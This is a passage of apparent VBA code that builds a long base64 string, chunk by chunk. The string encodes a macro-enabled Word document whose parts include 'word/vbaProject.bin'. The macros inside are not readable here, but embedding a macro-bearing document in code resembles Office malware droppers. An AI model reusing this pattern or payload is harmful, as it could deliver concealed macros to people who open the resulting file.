    sBase64 = sBase64 & "slM1785P00mE69DScyXRv4NL4F7Rs2sL7xjDJZL+2PlB8GkTRV9u/HbqgSW4FHaw"
    sBase64 = sBase64 & "gpzEMGK/61d0FS99/g1LUKXCKFoGjgWHOFxtoV+pi/QbdmKroJiGy/oVzdPM9sO9"
    sBase64 = sBase64 & "slbJfixYMljNGKYMfkubqBomStnBMC1tNWy2I0oYmDUFJqx+p5qGO/Cjdi6LBc/Z"
    sBase64 = sBase64 & "d24JWLlYV6uo/cSqWzsK9dfmuz8AAAD//wMAUEsDBBQABgAIAAAAIQDi/7osLAEA"
    sBase64 = sBase64 & "AD8EAAAcAAgBd29yZC9fcmVscy9kb2N1bWVudC54bWwucmVscyCiBAEooAABAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAKyTTU7DMBCF90jcIfKeOClQEGrSDULqDkE5gONMfiDxRJ6h"
    sBase64 = sBase64 & "kNtjlYakahqxyHLe2O99M7JX6++68nZgqUQTidAPhAdGY1qaPBJv26ere+ERK5Oq"
    sBase64 = sBase64 & "Cg1EogUS6/jyYvUClWJ3iYqyIc+5GIpEwdw8SEm6gFqRjw0Y18nQ1opdaXPZKP2h"
    sBase64 = sBase64 & "cpCLIFhKO/QQ8ZGnt0kjYTfptfC2bQP/8cYsKzU8ov6swfBIhCRgdpOR81Q2B45E"
    sBase64 = sBase64 & "p/jOS8hxhLs5EdjdhT5/X/6K4RTDYtY1cFvBcAn7eio+PBNfl9oiYca+xvqQPJa4"
    sBase64 = sBase64 & "S9SzxXfQ3Kf2mp+U5lzycs7B8wqJlG27Mz1M15HpoTW1jds5mTI0vFVJNXgUf9IU"
    sBase64 = sBase64 & "xM2cEF+QvJ78jYHYgcijbx//AAAA//8DAFBLAwQUAAYACAAAACEAdgVoAU1PAAAA"
    sBase64 = sBase64 & "vAAAEwAAAHdvcmQvdmJhUHJvamVjdC5iaW7sfX1UXMeVZ/XrFrQQSI2EJPRh6Qlj"
    sBase64 = sBase64 & "qWUjqYVkjOUvoAGBxUebRhK2FUNDP9RtN92d7gaBP5ElxyTjdRiv18FexyaOx2Fz"
    sBase64 = sBase64 & "vIkyyWTljCfBzpeSccYkJyer5HjH2PEk2kwmIRl7w2Yy1t5fVb3u181rARr+2Dln"
    sBase64 = sBase64 & "Sqd49926devWrVu3Pl9r6s3C6c98aeM7LCPczKzsw4vLWY4BZ5GRBwdjinz/8OLF"
    sBase64 = sBase64 & "izr64n+Ef1fhXym2yTa00XMZRbT5Jop2issp5lFcQTGfYgHFlRRXCRNghRRXU1xD"
    sBase64 = sBase64 & "sYjiWorrKK6nWExxA8WNFK0UN1O8guIWilspqhS3USyheCXFUopXUdxOcQdFJ8Wd"
    sBase64 = sBase64 & "FK+meA3FMoq7KO6muIeii+JeiuUU91HcT/FaihUUr6NYSfF6igco3kDxRoo3Mdg2"
    sBase64 = sBase64 & "Y7dQrKJYTbGGoptiLcU6ivUUD1JsoNhI8VaKhyg2UWym2MKEvjz0vE3CiO0SPkLP"
    sBase64 = sBase64 & "oxQ7KN5O8Q6Kd1I8RrGV/f/VR9pYhP4lqC3qWJieMTbEFhPWkcXovIy+wixMPjSw"
    sBase64 = sBase64 & "f/up/2XxAoZBUDhC2kcbXG6wkwfSy4c/Mgtnfhnn5ar/N8GfxrR2FmBBFqe2j7Ae"
    sBase64 = sBase64 & "1s/6mMb1sNCwkSkW9BtUBzLMR4+QS7HgUwLulBroZB7WRtZxK7WDm8GSFhao/DR7"
    sBase64 = sBase64 & "mj8HY4cpHkVHZcJ/Q2+Q39j/IaNu12b9H/j/CP/+AznO68hxXkuxkhyUi72dy/36"
    sBase64 = sBase64 & "5YUPv29hFQobtnOb4mEYI4jsGwTDx2JcAazSwyNh4KMm9BhTzlJsGN7Mx5kpExqM"
    sBase64 = sBase64 & "Nxc4TSmHuVEbaBqGi7jNFmfgAWNsclqQ187tvmFOXsHTMwe/n49jgTn4Wj5+jWSR"
    sBase64 = sBase64 & "4YyJDOAzyWUo4/JMz8kr6s6VaiJb8Ry84OPKwDulDJ4MPGDI3KWkdDiSpazxLPiz"
    sBase64 = sBase64 & "c/CyvebghQwXTGQA/SyXQejWAadkoisX4Z16u2TQ6PwDGXi97oMmPGF7IxIPmikJ"
    sBase64 = sBase64 & "Az89h17YiRPOcthugy27DHClAa4ywA0G2GOAOwxwl4B5Mwc4PFfOqMRDV2clDPxU"
    sBase64 = sBase64 & "Jv1pu7B5OHQJOw1wJWAT+gYDTUcWmoCBZjALzYiBZiwLzUQW/FlD3nMG+LwBvpCZ"
    sBase64 = sBase64 & "V+phVuId9KhCQ0m8R8I6fc3JfN6OYxwv9D8O+KTdBt1OSBhlTRrwUwb8BQlj3jpL"
    sBase64 = sBase64 & "sO2kaDsVg6dJWU7giZ7bcG6K3pOFvoPjpW0AnhRwQPCxwzdGAVfZbWj+EcAWgR+V"
    sBase64 = sBase64 & "9MBPyHIxjp8xlDuZUa6uq3MSD5/gQIESXynhlJyiLwxzvNDJiITxGMughwzchwAv"
    sBase64 = sBase64 & "9Xk2k4ZgzPenJA1ghuQMPpiLuCQeslUBJp2gLUYkDJozAs5H3ScljLpPSRrA5yUM"
    sBase64 = sBase64 & "2aYlDXQ4a6BxgAHBeBQbYKeEQVMpYBvgKsAm9WqQNChrUOZ10GNUwPnQ57iEedsZ"
    sBase64 = sBase64 & "+J8x8D9rwh91n5Q08P8XOI3dDlXaMYEjPtC5Q8BcJ5Z1Vma5izrNNK24augZzhEM"
    sBase64 = sBase64 & "V9Pq68ME58/H0398s+hJpFxJLyP0/lWCLZYqyMjKFZWLsXNa0KeHg1ricFyLtfj6"
    sBase64 = sBase64 & "NKyKKNyoeMwIZWjREpTl1kgw3BjujcT6fIlgJCzzoWRX9nzV0WBNf2+vFquPaZrA"
    sBase64 = sBase64 & "1iqv0t9AljxUkLs/FtPCCU8s0qPF4xxbrszQ32ez5GmNamFJ3R65RwuLPZFypdQi"
    sBase64 = sBase64 & "pycmgcrhtOk1Klc6KI8tbUGSCk2RyD390eqenkh/OOEN+oXyapXHiL4ySx53KBLX"
    sBase64 = sBase64 & "GnxhfwjVTyhniS6UhfZoyBdGXZLkRH+BaMcuQZ/JH1OPc5egrwv39zWGE1qs10f6"
    sBase64 = sBase64 & "AjahNFGe2UvkIV2RenuDIa0pGOcWmFCGKU8Z7D5LHrR3s9YXiQ0BU66cUcR0xiyg"
    sBase64 = sBase64 & "zl53sy/sO67FuFLLlWmiHb0UvRYbCPbo9luuYGoymYXem/DFEmkZypUqop/JQn9b"
    sBase64 = sBase64 & "vxYbkvSUN9HP9VSuJCiPKpfJmYG3g8yTar+vKBNE354tT8Qd03wJrTEcT/jCPcn+"
    sBase64 = sBase64 & "8ZZVTn9MQlsi1BwZMKiW6OGXXs1CH4onYiEtLPVUq2A69OsstN6QpkWZ8DZwh3gu"
    sBase64 = sBase64 & "bAE7NziYWMJi9MfoJXjBQ8H5ARpkcuFxqYDiLazN4lhFVTcxUZ2tMTTX0Yhg00XX"
    sBase64 = sBase64 & "/1p47reT7wsNxYugXUwgb05jvrcJMOrodSShJwVkpfnqxYsvKCnpLayFnO19FPGv"
    sBase64 = sBase64 & "nOL1FCvYLolxpUHuOTjjv/2U7wG5mzzjIN6WaZUkGhb7CKrUkQtSWlJGoEsP+F8e"
    sBase64 = sBase64 & "EruH2CG8ZnWZMiXTM+mMIRM3ylBP4C5etHKDEYGmBCqewVO7FZ0XwpOy/c5QPM3T"
    sBase64 = sBase64 & "XWnpVikr4IctkGu/gpXfYuXCChRyuRh2sVJ+It+qy1VhKhdWq0KuyvR0KRdWp5Ar"
    sBase64 = sBase64 & "eOrAPHLfzIvFu47XYWPIxGGlCrkDmfq06HJXmcoNGHJfs7pG6biMcnVez2bqS2wq"
    sBase64 = sBase64 & "E9967qIXyxfDBuozlbUdGkzrg1WuaIdb0/Us0+H6RXqTaTsBFu3Qothti5cbq12U"
    sBase64 = sBase64 & "ZbNkyL1MlzujXCkX3L6Qy2MqN4YTkd5mmv9cMr3dNP+FZPqReeyvQ6latvh6d9lE"
    sBase64 = sBase64 & "vSsz652r1/sOU7mHbbpcx0zTx5PpORaz9Mlk+l2m9Zq26f2uy5Q/ximRv9s0v7pM"
    sBase64 = sBase64 & "z++fR2+9ClbLeNfxOmwMmTisyKG3kCVbvw3M02/vVkblQkHHL6RcR44odyyzvWx6"
    sBase64 = sBase64 & "uSFTO3Ll6PoKm8qF1b1Ij5rqK5qj6zM2T/8bULBKx7uO12FjyMRhJwCynsusV3Jc"
    sBase64 = sBase64 & "GTSV25576XoBFvq+V5m+DLmGc4Vcs5lyJf2ZuVzj88iFnQORfv88+nxQwQof7zpe"
    sBase64 = sBase64 & "h40hE4edBshdpmSzE3O5O+y6XMNp6cVSrkG7bgfm9cKOhcj/8CXrtWL1aQW7D3jX"
    sBase64 = sBase64 & "8TpsDJk4h8wDr2Dsd7Zkv/vYPHYwoly4jHKxIwJeo5n6TNrBJ0zLnViu6+Mxc/+f"
    sBase64 = sBase64 & "TH/ctN8CFnKPKtjVwLuO12FjyMRhFwVlTWaV+wlTubrydLmeNPf/yfT55H5K6Vix"
    sBase64 = sBase64 & "eLln84T9zmSVe8xUruIVulzPmMpVmUx/dh47eU6ZvQy5z6wQcqvWbH7MXO4pKdfO"
    sBase64 = sBase64 & "U+Np6TPYaZLloN9cYSmW8/cXlWj+4uXz5Av52q3Zxq2X5tHLhBIoWHy552S5I5nl"
    sBase64 = sBase64 & "JudXnzf1NxfydX/zsrn/L9Db8wum7e1Mpp8x5d9QoPP/y3n81VcVdeXi6z0pdfVq"
    sBase64 = sBase64 & "hj3YknZ81lSu6aRcXzNNxxa+SH91nvb6ujJ2GXIPrhTt9etMO07aCTxK9nJXrH5d"
    sBase64 = sBase64 & "UQsXX+6MlBX7AWX8vooIKf/+rUv6mxz2Ak93rpJ8ZCmB4e8oVRLH8zlEvsDwOaXD"
    sBase64 = sBase64 & "FP99JWqKf0MZMcX/nTJuip9Szprif5ReD4nvHj2vjGxJ0bsN9dOfOizo31LOLop+"
    sBase64 = sBase64 & "WrmwKPr3lOKti6G/oDQsiv7XyuAi6AFjJyaTvuv0bxSHCb6scEaZugw7HCzEZpeg"
    sBase64 = sBase64 & "Xc6PT0R4VXaF4Knfm89/CnV/k36/w27wJyqDvO+b2nFZ4R+VkdWLl9e5WvRXBBuz"
    sBase64 = sBase64 & "JfH6NmPw1MYkLwRd3obVurx/MpUnkExPr49xHaUyyP2hUrlm8XJPr8bhlKBdyc8l"
    sBase64 = sBase64 & "RZhPz7guZybX8jl6Zta09KSeFWtx0eLlHV2DmzyCtpLfjxPhVYt4ZsqzYo48tjR5"
    sBase64 = sBase64 & "kvOt0zmmePW0PQ0/u0aUcwUT84Cu0/lp6Sk7WmmdvIz6RYtSdr+K31EUIVv95tq1"
    sBase64 = sBase64 & "I00e8EJ6dntfbbWvX7ycxWtTcjbwe4YiLFzOoiztsM5Un2pGvcbXpmSRRZqGTfbh"
    sBase64 = sBase64 & "tbjj2XW6OEt5G03L6zq9OQv9liz6xYzTDJ+xv5LEl2QptzQLfnsWvDNLuVdnoS/L"
    sBase64 = sBase64 & "gt9tioduxRhuHjbZp9dh17KscL/1zGXYUdf6lB2tFneEeFi4HVVkaafKLP3ygHVk"
    sBase64 = sBase64 & "w+LltBen5DzI79aKsHA5b8wi581Z2qMqC74mC5/aLPT1WegbsvSzW9PtaYOon4Xa"
    sBase64 = sBase64 & "5pL9jF0oFv2sKYs9ZrPflkXaNVZOc+nLCjusYxsvY/zbkGrXEn6PW4TU+HeHqRy4"
    sBase64 = sBase64 & "nrawecaxtPz6+Ed+IQu+Kwv+xWSd0vHmeiorDFsrNy9eHzMbU/oo5/fSRVi4nUez"
    sBase64 = sBase64 & "tGcsix0mstR3IAt+MAv+3ix4c/2op+9Pw8/gcwG2EDuf2gQ7V08/mJbfhU8DFpTf"
    sBase64 = sBase64 & "sRn5ywoft05dRvuMbp5vXjxqWt8zmxdmr2WFz1jHr1i8XM4rUnIV8TuvIqTmv8+a"
    sBase64 = sBase64 & "ytVwhS7Xc6bpgWT6fHY3btr++YUTSbxOr8PGkIkz8upknUn8k+IOK5Vnrueu0+b1"
    sBase64 = sBase64 & "6B79sdKxwHUfnt2jP1GmVi2G/mcK7hAsnP7vFdcC6XHruHv0XaVrgfQI3aO/UEYX"
    sBase64 = sBase64 & "Rf8rZXJR9L9Jm1fNRw+b1s/njAF7o/CTOMPFfgn6JPSu7wE45VM/EzcGff/PGPS1"
    sBase64 = sBase64 & "I1YmUxT1NsdZk77vzW/HUV2hf+zlYX8Iazfsd/Kbo5CFcFg3O6ziliDmLMVbqR+v"
    sBase64 = sBase64 & "FzcOMdbhnAdnKlhnNFAa9iEG6Ym7H8a2wnms3hbQsT7f19dfxmDcm1C34qumK2lV"
    sBase64 = sBase64 & "aEn6NNQL/KEXo56hX+BRvhFvDHpbAEphzChFWhObIG6Ruuv6CpnFya5mx1gb65X/"
    sBase64 = sBase64 & "ruYXOiqY3ynvAuICDnaXCXZQJZlHwEW4sdElYXTdgKQBHJV5AQ/K+4X8yqGA+T3F"
    sBase64 = sBase64 & "UcBp9xTtfH0/JmlAP26AsQOdvJ86J6+8nyrxLno4cMlTvwMqYZ1ev586wvHifuoo"
    sBase64 = sBase64 & "4JPyvq+EgZ+QMAaiswLGpJWdl3jIMyPx0NWsAe8oSMlcjA9kTGRWJR57grBaHT+W"
    sBase64 = sBase64 & "Qa/LjB1UXeYLBnjWANvxR8LFEsbY4TTgqwx4D4cNssn6BoCneqn0GJEw6jIhYF7H"
    sBase64 = sBase64 & "MyZ5ccf0rKSBOs7LvGjHCxLGnHDWwFNdleKJXc5MntC5S9LspkeDgDnPQQlzOSXM"
    sBase64 = sBase64 & "5TTwPCNh0GPn0kzmc5IGMl+QfFDurIEn7wSSZzFgIx95D1sVNFweJ2B5D7sBsEXg"
    sBase64 = sBase64 & "PYDlPexoJp+Tol0GTfCQB14H/FHWhIRhP2fm0vO7ztOCht9dxh0rwNxOClNwMeC0"
    sBase64 = sBase64 & "vI78mwl2ChoH1pABAzwsYeTF7iDBRZBhQuKhn/MSD6c2bcDzBan0D/zisa5bAfM2"
    sBase64 = sBase64 & "KuaFpNcd96SxIwgYde9YnepfXZn0sh9hpw/wjfQ4I2HgZzLo9f6FESPZRwBL2/AI"
    sBase64 = sBase64 & "mHetqIT5HXcB55fSY0TC2Mk9I2m4HiSMek1LntxvSDz3Gwa8o8jgN9BoZn5D4lFW"
    sBase64 = sBase64 & "QMLAj2bQ6/U6z/HCrqYlzP2GAbZj94dgB8qVMPTslDBoXAZ8FYfn9qMGEzzsMAC8"
    sBase64 = sBase64 & "tNtBAeeDHntJuq74DhThMSJOSBj4aQPNBQELHWYpa1bSw2a4gvW7+AIWd/EBZ+QF"
    sBase64 = sBase64 & "qkHSgE+XzMvbXcL7kc3A86yB56QJT5jaOQNP7O0gL/rLjIThB9T1KT5OwGY+UNDY"
    sBase64 = sBase64 & "yyHnXBruW4YlDZp23IQG8pw1wYP/lMjLfcIFDhfnV9FjltPb89F2lSCUNFUShh16"
    sBase64 = sBase64 & "AKfzzMc4MihouP2PzaXh+AmOF3OAs4Ke+4HJTHpJM2WgOS9hLrOEK+gxK2HI7NqQ"
    sBase64 = sBase64 & "6lOVGzJ5ynmCxENmzAx1/EQGvf4dzgzHC5uflTDKKuZGnd52vH2B1/2YCQ3apUPQ"
    sBase64 = sBase64 & "8PExKmHIjJmpbhvjJnnR1hNZeE5KPmij85IP9MY/5jehdwCvj18C5vQNJvSoS4ek"
    sBase64 = sBase64 & "Qd1HJAw5RzPp9TmepAH/8U2Ged0cejmvk3i0Kdb5Or5Bwjq97uuwmtf91ZgBnjDA"
    sBase64 = sBase64 & "ZyUMmc9l8AFcxcSqRfeHDlwxJpm57zXAWEnr8BkDPAs4gyfGoCoMhpLnMGBJP2qA"
    sBase64 = sBase64 & "zxtgrBaSZQE20f8ZScN9i4C5f5iRMPcnqqAB7AJsYp+VkgayVUm4lB4eDjtsfnoM"
    sBase64 = sBase64 & "muSFPqcFvR3mNSNh3l7bBFxFjwYJg35EwNyuxgBn8IStTkgatNGUhPl4mkkv7Wpa"
    sBase64 = sBase64 & "0mB+eGGbYQxFZzKxK1XiIXNAwsCPZNDr/X0K+JOiv583wLMShrspvjIFuwxwg4RR"
    sBase64 = sBase64 & "l64rU7IFgDcpK8rxgn4wg0Zvr2HJE7oaMZR1RsLQwzkJ87HehA9shn8cJ3VbDNhE"
    sBase64 = sBase64 & "t6qkwcNZavhGcQ690GGHxMMvjUsY+LMZ9CWyz/JjP1lfO4fT5YSeHcDL+rokvB1l"
    sBase64 = sBase64 & "ZaEfljToTuMGeFLCGHqnTfKi289KGohbjEJM+l0V8JI+akID1KikOUCPs5k0w8uh"
    sBase64 = sBase64 & "2jSbn5X08BXqjrk8QdMFvKQZyUJzTtKgjjMmNNAPHxAy8OiPTuClrVZKuJ4eVRLm"
    sBase64 = sBase64 & "9mbAn5Ew2npWwry9dgoYOncZYI+EoduohFV6jEn4CD3OShg27ICypT6rJOyiR8CA"
    sBase64 = sBase64 & "H5NwJT0mJcznABKGP3RdI2DoLSBhyDMhYeQ9J2GsffiiXNarSsJo6w4J4zFooJmQ"
    sBase64 = sBase64 & "MIqclDBcw4wBLt5l4GmAOySMukQlDPoxA82khPk4LmHoh//wjdShS8LI6zHgByWM"
    sBase64 = sBase64 & "vGMGmkkJg/8FAw3/IR1J45QwHwskDJpBCfM+bsCflTD0P22Ai10p2CNh6HnEAJ+T"
    sBase64 = sBase64 & "MHja9woYNqYCTvdL4ptnTuOw9dIjKunB4vzelI/ig6EhL4LFUkzYKYf4AOznDL8A"
    sBase64 = sBase64 & "pN70bwgsxiKcz0amqkeDYX/kRFyt9jSqtVpPyBfjn3bGl6IcBPApYOquXbtUfEIL"
    sBase64 = sBase64 & "gONfYnYGf11A8Sk77FkE0K8S9LWRPl8wLHO8xPKT9Kt5ninJx8bxT9n571Xw/EUi"
    sBase64 = sBase64 & "P/9cVd2jehtrk8USndi/n8sPO8DAF6Xh11PczNOxE4v0zabp2yhu53R8gWSQC7vO"
    sBase64 = sBase64 & "Qq5iIVcLaXhAI833BrnauWwvMcccvk/Z+W6wrKdRX9hN1vGZ9eDf6Gfhh91iPZ+U"
    sBase64 = sBase64 & "z8a/X+fyqUI++VGm6o6EE7FISJXfmepyZpbn4uY6F4/dbjM83/3OqA924TPksmM3"
    sBase64 = sBase64 & "XMiVL+Rytzan2jF7O2FXPk3f4tNPMoT2YF8wfDxVjzyiX0WxiOuB72kayscOvFFP"
    sBase64 = sBase64 & "2KVfmv6n88ml/tc+FOVfFS8V33+2YReesbvYBzbsTuKJe5d44p4lnrhXiSd2IPHE"
    sBase64 = sBase64 & "vUk8sdsYJb8zal3aeq6gepIx4ZvdBOq6lHr8SO3L1KE/aMB5BDw63hm949xFf99u"
    sBase64 = sBase64 & "+6ABZzr6e5HyQQPOd/R3G73jPEZ/Bz+cpejvVnrHWY14/yLZwwcNOCcx0uO8RU+3"
    sBase64 = sBase64 & "0Hvx1vR37ITq7zZ6bzCkO+gd5zLG9EGZvpTtsJzaoUELRbVYfMn4Uj/Bfin7COyn"
    sBase64 = sBase64 & "ED7k9wpaYBn7r+wgu5fdzakEvpR9XbGwHex9Be/vZ6F7XylV/w+nm+F0M5Rvlt5/"
    sBase64 = sBase64 & "xHngL3Iq1HM7bNVVX1W4W2ZBstvzXB6cmiHfHxUVIxz7k7KCXUG5qZ0NOUA/welx"
    sBase64 = sBase64 & "YifkV9cQYFHZOuVPlI9ZRV3saeUwy7/yX3lKpRu5Iv0i/0WoGU6xm33IRxVRHka5"
    sBase64 = sBase64 & "pWxPFeN3U3WLWt2fiFAH6w0eTzpv0c5LVx6N0dAO1xN2jD+wnUu+Y6cYbYmosgvU"
    sBase64 = sBase64 & "XiOkjR24Y0/vNqtZO/+c9FbK1HZyzCeCiYAax08OqNeoH8VPCai+Hvw2hdobjImf"
    sBase64 = sBase64 & "TxB8XiGPiZ9K8A70MGETKvsVtfKvqbRSNsrLzJHNoBIkyn1WlmdnNzPVSz7I74v5"
    sBase64 = sBase64 & "1X5MRvp8Q2rI13OP6q1rO9Loruv0tle3td+g9vpCIbUbCYmIkGhXJBwaurQc6RJk"
    sBase64 = sBase64 & "lo981VUvKnySQuFesgcnjeL30FPNEfQqs1tL2XOKwjWZw3MCt42do1r+RllGdryD"
    sBase64 = sBase64 & "CUNDPvyCEPIZ+ZqVM7lM0GM2IfXuDmhUuxMBLREgPQQTajCu+kIxzecfUmP94TCN"
    sBase64 = sBase64 & "kzq/hcj1LPuaTUj2DMuzemR5+CUmPDEDQrlXMLU6kdD6ognoVbQ4la/Ghc0my9Nt"
    sBase64 = sBase64 & "qZQ9RSxTZSLA3rBUVywqy7daLC+Td32ZRvInZPrL7H1LddXrBn0sTv4hjH82IfeI"
    sBase64 = sBase64 & "fA7bUuX9reQLPH7h6rNU3y7b/O3A+79tafv/Tur/TZHjxzX/Lpon8+m16vT5B3zR"
    sBase64 = sBase64 & "4L7ybcYfrdm5hH6An/PwdsAJzge2Cf5OmrXAsxv9N2bMKv3V+wilsLK0VhDpwqNb"
    sBase64 = sBase64 & "aEZWqr5Fnn0HW2n1k77slP8VmuE5+8O+AV8w5OsOaTt5qrR/Reh1WllavW4nvXJt"
    sBase64 = sBase64 & "HoxF+qOYP3bTkBkIRkm9YlHBfQLW/UuoV9ziEHqtXAu9enAuxN9xGkV6Tr5P8vfz"
    sBase64 = sBase64 & "yXecLH1g42dHYhxbh3ecHxEXjpV8OIafB/H3Mf5+hv/lpz4Mfa6Gj7rvUksWUcvV"
    sBase64 = sBase64 & "yx6o+7FXcPeNgjPBFaHFYpEY2SFzWQupZVZb4W88Ftn/LeBURO37Hh/rxfiwjvpF"
    sBase64 = sBase64 & "i6IvbPCe7ieLKL032W9eYWtEeeGIepw3h9+X8BlLFHQoF+M/yp0ylCXs6j2yMgv/"
    sBase64 = sBase64 & "SV+jPKUcW8rKrbDOdVbEUgbZUhLNlUfWXwxU5vWXcjSY5Kc5Ca+vKHvO7CGZntJ3"
    sBase64 = sBase64 & "nl7/sLYzvRyc/KOcacz4LWLegvnKDna1tZ5WPy/TzHIHK7NiV0Lgd1sxf8ENA5Sc"
    sBase64 = sBase64 & "okMa6JwSD7qL/IZCpp52sGIuKvzhdu5/dZmh5yc4/Q62mXSJWEzxaisoVeK/ilYC"
    sBase64 = sBase64 & "HTYxG1OpDGPNQW/0C8Kf3KUI2QGXyHH1rqR/2cL9S4lVf1etYr22klbjQi7IsCXp"
    sBase64 = sBase64 & "f+4im1aTbyWUVkpvHUpu2riwxSrKEJ4IZYhyVasoS+BRlo7fxPPnyfxOmh/YeJsV"
    sBase64 = sBase64 & "8tRCakMLOwa7IW74K9rQyTnAz2GlmZkvkxLtjJszeM7IJ27V6O2gj0vgI+QRMy5z"
    sBase64 = sBase64 & "+3FaU/NtpxX2BD+KmzxL6UcrqGS5ibNHPRqJ3SM6MMmiJcQYZfpDaUvsV3HbTfg7"
    sBase64 = sBase64 & "nDaT1+Pvwj4qqE0ryQb2K/gc9Cd8JqDrpYLwM9yu9nM7q7T+E8dPK4dYO0NfUSlF"
    sBase64 = sBase64 & "6NcpqrkTugU16P5e0gEGXQHoklrYyQRtGO2fL8qrrro56Sf4+JdvPv6hBN7+K+T4"
    sBase64 = sBase64 & "t2Jp220bSer1DWh+9WhwV31QpVY6QXLHSf4TNO2lplvK+QRuNIr2cRajfXBO/4Gt"
    sBase64 = sBase64 & "o1joAfgox4xwDN7H+Ts/e6d3MbKsIgxO2pHu2CD5beD8Nuj5OjZAzz/mvl9lN1Pb"
    sBase64 = sBase64 & "30htfLcCj1eV7M9VhD+ftIRSPit8dt58aK+OPLTX1bydM5ZlcoqLaXY4ktCn2Mn+"
    sBase64 = sBase64 & "eID7c/wqI9oVv9SIJ64bCHl+ouh+8RXybjp/PviooBA+BjaV4ijk4vP/5XL+vxz8"
    sBase64 = sBase64 & "buR+VmU1VId7+YoFdcgsR6errhpQsIR9BbtpqjOo/xKeqoX7+xYgAcqvkuVX8vJr"
    sBase64 = sBase64 & "5Pj3RwV+tDap99qMcW8LyqNR/0QwpoWwGvT5fVEqnZaFkf6w3+DLQP8M81jP2+X4"
    sBase64 = sBase64 & "b88cn8A7NT6Vslv5iA9J7NidIsoOm8p+pmCEEnsFjjnjstCHyCu41pMGH5RWkNIf"
    sBase64 = sBase64 & "vO4zrE16WFAZ69sgGUK+lqR8DUb5LPp41sTHMzutNteztRRVwqT2QsBXSN/CpX/L"
    sBase64 = sBase64 & "ID1TdOl5/+F230TyHbGeJr74eT2V/opRC/KKVGCMs/AmqoMYlxQmRqWmOeOXXo/U"
    sBase64 = sBase64 & "+FNPfux00o99ljRRlTt3nPostRd2qtEKRvpMu5s7nq2VdhHnHiosfVNqDibGNjGu"
    sBase64 = sBase64 & "HeDj2mTO0vrHdSQBfthRrY+E/LRMwEa5Jrc2l84v8ns9Yj6/kc/n+V8P/xvAoSUP"
    sBase64 = sBase64 & "fFyjtzdYtxW/LjxDGtrIvD2xYDRBHmZ3fTCkeYfitOpu7b5b60mUMj/Z7252LNnv"
    sBase64 = sBase64 & "7qCWP2a9ivUSfm1y/HsFpyiqs1fUED4rvdd1GPxLl1zn49eWZwwcA7yku5J20kXt"
    sBase64 = sBase64 & "T3MrWnffbf3Pspx0++qitByL8CV7DL7EadXz6/aD9xeZzi+Uhd+LTPBL54N82edL"
    sBase64 = sBase64 & "2CV1YpNiKNOmdHrUHvUW6/9uvv4X6wKn3Ljya+Gg5k/l7+B2uNTrfxeVyH8KMxSi"
    sBase64 = sBase64 & "ntAQSfQGBzWM0kebG9WBoE/N/L3MnUtpn/yelxhvN8Em+f0r/l7F3/ldK+F/+Du/"
    sBase64 = sBase64 & "byXG701iP+gAU91N3sbaTu/Rbq2vKdLjS9Boct91FdUV+/deW7nLXbN/7669e2v3"
    sBase64 = sBase64 & "7qqscZXvcrkqXK5KV0Xt9TUVDxjH/bPE74usg2OuYfeT1WHW9UVWzeDPjJiXGHaO"
    sBase64 = sBase64 & "jZgBhv19gUEQuWxpNH9LmGVpmB8SJicNU0iY3DQ+f8bXVUYa7HwsT2K2EwY1yEuj"
    sBase64 = sBase64 & "6SLMijQ+dsLkp9HkEKYgDfNTwqxMw3yV6ybFB/q+lqmNpO3G2mA86kv0BNT7XC5X"
    sBase64 = sBase64 & "uWu/y0W61f+4dUiE/RUP8PxGfc9yfYs59DXsQV7mGoZzC6FvgSmRNYa+BWavzAV9"
    sBase64 = sBase64 & "AyPqJ9aiRj7AQN8pPsBA3+l8oO8Un0mpb0Gjc4a+0/lA3+k00He6PNB3Og30nY6B"
    sBase64 = sBase64 & "vlOYeqlvnY8Y86F9McL/Qu44IF1lMRrHJ2iOuYNFk344yse95cn5zyr4E5x5iknW"
    sBase64 = sBase64 & "9gZOU6oOE4e5s62wwR9PbRX++NxWMS5MbhV+GaV+qMAnJ6wYJwBh/RKLRBLHeoJ9"
    sBase64 = sBase64 & "A+UqpVzFHrYqlDLAOWI9nUt6BX0D89Y11bnb4Wrqg4ONtWVqrRYXQ00kXJbyRa1h"
    sBase64 = sBase64 & "tb6NJD8aDO8r77ytP9hzD9HXhY8Hw5oWwxkscb+KnbZCAv7/GXB/fi8fHwa5L0/3"
    sBase64 = sBase64 & "4/eSj/+YYdaBdOBGiAZfU+orcDGXycw5kjYvAOYTWfNZoXWuV0GX0rTgACrjDEiX"
    sBase64 = sBase64 & "O/t4YhfzlYzVtxhHwnwcUbeIcaR4S2p+Tx6ct/sBVWWPyTqYtTlf/12xtOMKRv6G"
    sBase64 = sBase64 & "9naP6mn1tqvOZm9Hc1M5X5Uv6XnSZqGvUavYH0GbHTtWqj5hxZoEZ9DG9BKRXmKW"
    sBase64 = sBase64 & "rrIneYsfi6VSBf4pgQ9n4scEPpGO38Ee5+M0buU+Zed3avl4NXKF6EeDm8X8qpgJ"
    sBase64 = sBase64 & "lezGYZsWIxDa2l2x26XPrsb5Xg5XH3vW+jWSctxaU7XOYqXc+UzOF3fh7P8VWmn4"
    sBase64 = sBase64 & "otFQsIfvfey5Ox4JC+oXrGL++5xVvL/IPQvgbewlkvUZrgHYz/QmYT/nN4n9wvtK"
    sBase64 = sBase64 & "uOmUHCgx2o7CSh6A1Yh8/PyTj8NLes9HrQsnYkOqJ0ILxaW1lyJ8YSjaAzeWX2bl"
    sBase64 = sBase64 & "vD/cRKuVYxYl2SfS7QaW7L3d217XrDa21Le2NVe3N7a2pHqQaPdMXnq6kafgl8Pu"
    sBase64 = sBase64 & "POyta/tIelqqPOF1SvkJhVl+zC35oUL8gEl6Kd/NNstnZ3fWtjZXN7bMKTm9XOwM"
